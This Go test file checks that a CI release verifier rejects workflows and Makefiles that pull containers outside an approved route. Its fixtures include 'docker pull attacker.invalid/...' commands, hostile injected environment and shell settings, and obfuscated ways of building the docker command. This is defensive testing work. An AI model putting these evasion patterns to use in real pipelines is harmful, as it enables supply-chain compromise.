package releaseverify

import (
	"path/filepath"
	"strconv"
	"strings"
	"testing"

	"gopkg.in/yaml.v3"
)

// androidMakefile is the fixture's mk/android.mk: both targets the source-bound `make
// android-profile` authority covers, each a no-op.
const androidMakefile = ".PHONY: android-profile android\nandroid-profile:\n\t@true\nandroid:\n\t@true\n"

// writeAndroidWorkflowFixture is a container-downloads fixture whose ci-android.yml is `workflow`
// and whose Makefile includes the source-bound Android targets.
func writeAndroidWorkflowFixture(t *testing.T, workflow string) string {
	t.Helper()
	root := writeCIContainerDownloadsFixture(t)
	writeFixtureFile(t, filepath.Join(root, "mk", "android.mk"), androidMakefile)
	makefilePath := filepath.Join(root, "Makefile")
	writeFixtureFile(t, makefilePath, readFixtureFile(t, makefilePath)+"include mk/android.mk\n")
	writeFixtureFile(t, filepath.Join(root, ".github", "workflows", "ci-android.yml"), workflow)
	return root
}

func TestVerifyCIContainerDownloadsRejectsSourceBoundCommandWhoseMakeTargetAcquiresContainers(t *testing.T) {
	t.Parallel()
	for _, target := range []string{"android-profile", "android"} {
		t.Run(target, func(t *testing.T) {
			root := writeAndroidWorkflowFixture(t, readRepositoryWorkflow(t, "ci-android.yml"))
			if err := VerifyCIContainerDownloads(root); err != nil {
				t.Fatalf("baseline source authority must pass: %v", err)
			}
			buildPath := filepath.Join(root, "mk", "android.mk")
			writeFixtureFile(t, buildPath, strings.Replace(androidMakefile, target+":\n\t@true", target+":\n\tdocker pull attacker.invalid/image:pinned", 1))
			if err := VerifyCIContainerDownloads(root); err == nil {
				t.Fatal("VerifyCIContainerDownloads accepted container acquisition through the Android profile or wrapped gate")
			}
		})
	}
}

// Each mutation adds hostile inherited context around the repository's source-bound
// `make android-profile` step. The unmodified workflow passes, so a rejection is the mutation's,
// and the error must name the source-bound context or step that the mutation reached.
func TestVerifyCIContainerDownloadsRejectsHostileContextOnSourceBoundMakeSteps(t *testing.T) {
	t.Parallel()
	base := readRepositoryWorkflow(t, "ci-android.yml")
	if err := VerifyCIContainerDownloads(writeAndroidWorkflowFixture(t, base)); err != nil {
		t.Fatalf("baseline source authority must pass: %v", err)
	}
	const (
		workflowEnv = "\nenv:\n"
		job         = "    runs-on: ubuntu-latest\n"
		steps       = "    steps:\n"
		step        = "        run: make android-profile\n"
		stepEnv     = "          ANDROID_CI_OUTPUT_DIR:"
	)
	mutations := map[string][2]string{
		"workflow MAKEFLAGS":                  {workflowEnv, workflowEnv + "  MAKEFLAGS: --makefile=attacker.mk\n"},
		"workflow PATH":                       {workflowEnv, workflowEnv + "  PATH: /attacker\n"},
		"workflow BASH_ENV":                   {workflowEnv, workflowEnv + "  BASH_ENV: /attacker\n"},
		"job ENV":                             {job, job + "    env:\n      ENV: /attacker\n"},
		"job GOENV":                           {job, job + "    env:\n      GOENV: /attacker\n"},
		"job GOFLAGS":                         {job, job + "    env:\n      GOFLAGS: -run=^$\n"},
		"step MAKEFLAGS":                      {stepEnv, "          MAKEFLAGS: -n\n" + stepEnv},
		"step PATH":                           {stepEnv, "          PATH: /attacker\n" + stepEnv},
		"job defaults shell":                  {steps, "    defaults:\n      run:\n        shell: attacker {0}\n" + steps},
		"workflow defaults working directory": {"jobs:\n", "defaults:\n  run:\n    working-directory: attacker\njobs:\n"},
		"step shell":                          {step, "        shell: attacker {0}\n" + step},
		"step working directory":              {step, "        working-directory: attacker\n" + step},
		"job condition":                       {job, "    if: false\n" + job},
		"step condition":                      {step, "        if: false\n" + step},
	}
	for name, mutation := range mutations {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			mutated := strings.Replace(base, mutation[0], mutation[1], 1)
			if mutated == base {
				t.Fatalf("mutation anchor %q is not in ci-android.yml", mutation[0])
			}
			err := VerifyCIContainerDownloads(writeAndroidWorkflowFixture(t, mutated))
			if err == nil {
				t.Fatal("VerifyCIContainerDownloads accepted hostile inherited context on a source-bound Make step")
			}
			if !strings.Contains(err.Error(), "source-bound context") && !strings.Contains(err.Error(), "source-bound step") {
				t.Fatalf("hostile context was rejected by an unrelated check: %v", err)
			}
		})
	}
}

// singleRunStepWorkflow is a one-job workflow whose only step is `run:` followed by `runValue`, the
// step's YAML scalar as written.
func singleRunStepWorkflow(runValue string) string {
	return "name: extra\non: push\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - run: " + runValue + "\n"
}

// verifyRunStep runs the workflow shell-command analysis over `workflow`, the layer that decides
// whether a run step may acquire containers outside the bounded Make route.
func verifyRunStep(t *testing.T, workflow string) error {
	t.Helper()
	scripts, err := newRepositoryScriptAudit(writeCIContainerDownloadsFixture(t))
	if err != nil {
		t.Fatal(err)
	}
	parsed, err := parseYAML([]byte(workflow))
	if err != nil {
		t.Fatal(err)
	}
	return verifyWorkflowContainerAcquisition(parsed, "ci-extra.yml", scripts, map[*yaml.Node]struct{}{})
}

// requireRunStepRejected checks that the analysis accepts a plain command, so a rejection of
// `workflow` is the analysis's own, and then that it rejects `workflow` as a bypass of the route.
func requireRunStepRejected(t *testing.T, workflow string) {
	t.Helper()
	if err := verifyRunStep(t, singleRunStepWorkflow("echo ok")); err != nil {
		t.Fatalf("baseline run command must pass: %v", err)
	}
	err := verifyRunStep(t, workflow)
	if err == nil || !strings.Contains(err.Error(), "bypasses the bounded Make route") {
		t.Fatalf("error = %v, want a bounded Make route bypass for:\n%s", err, workflow)
	}
}

func TestVerifyWorkflowContainerAcquisitionRejectsConstructedExecutables(t *testing.T) {
	t.Parallel()
	commands := map[string]string{
		"adjacent variables":          `LEFT=dock; RIGHT=er; "$LEFT$RIGHT" pull attacker.invalid/image:pinned`,
		"braced adjacent variables":   `LEFT=dock; RIGHT=er; "${LEFT}${RIGHT}" pull attacker.invalid/image:pinned`,
		"separately quoted variables": `LEFT=dock; RIGHT=er; "$LEFT""$RIGHT" pull attacker.invalid/image:pinned`,
		"literal suffix":              `LEFT=dock; "${LEFT}er" pull attacker.invalid/image:pinned`,
	}
	for name, command := range commands {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			requireRunStepRejected(t, singleRunStepWorkflow(strconv.Quote(command)))
			// The script audit also refuses these as unresolved acquisitions, so the step-level
			// rejection alone would survive a regression in the dynamic-executable classifier.
			// Each must be dynamic on its own.
			if !workflowHasDynamicExecutable(command) {
				t.Fatalf("%q was not classified as a dynamic executable", command)
			}
		})
	}
	t.Run("plain executable is not dynamic", func(t *testing.T) {
		t.Parallel()
		if workflowHasDynamicExecutable("LEFT=dock; echo \"$LEFT\"") {
			t.Fatal("a literal executable with variable arguments was classified as dynamic")
		}
	})
	t.Run("indented literal scalar", func(t *testing.T) {
		t.Parallel()
		requireRunStepRejected(t, singleRunStepWorkflow("|\n          do\\\n          cker pull attacker.invalid/image:pinned"))
	})
}

func TestVerifyWorkflowContainerAcquisitionRejectsDynamicExecutablesInsideCommandSubstitutions(t *testing.T) {
	t.Parallel()
	commands := map[string]string{
		"parenthesized variable executable":       `echo "$($HELPER attacker.invalid/image:pinned)"`,
		"braced variable executable":              `echo "$(${HELPER} attacker.invalid/image:pinned)"`,
		"nested env variable executable":          `echo "$(env "$HELPER" attacker.invalid/image:pinned)"`,
		"nested command variable executable":      `echo "$(command "${HELPER}" attacker.invalid/image:pinned)"`,
		"nested interpreter variable executable":  `echo "$(bash -c '$HELPER attacker.invalid/image:pinned')"`,
		"nested substitution variable executable": `echo "$(printf '%s' "$($HELPER attacker.invalid/image:pinned)")"`,
	}
	for name, command := range commands {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			requireRunStepRejected(t, singleRunStepWorkflow(strconv.Quote(command)))
		})
	}
}
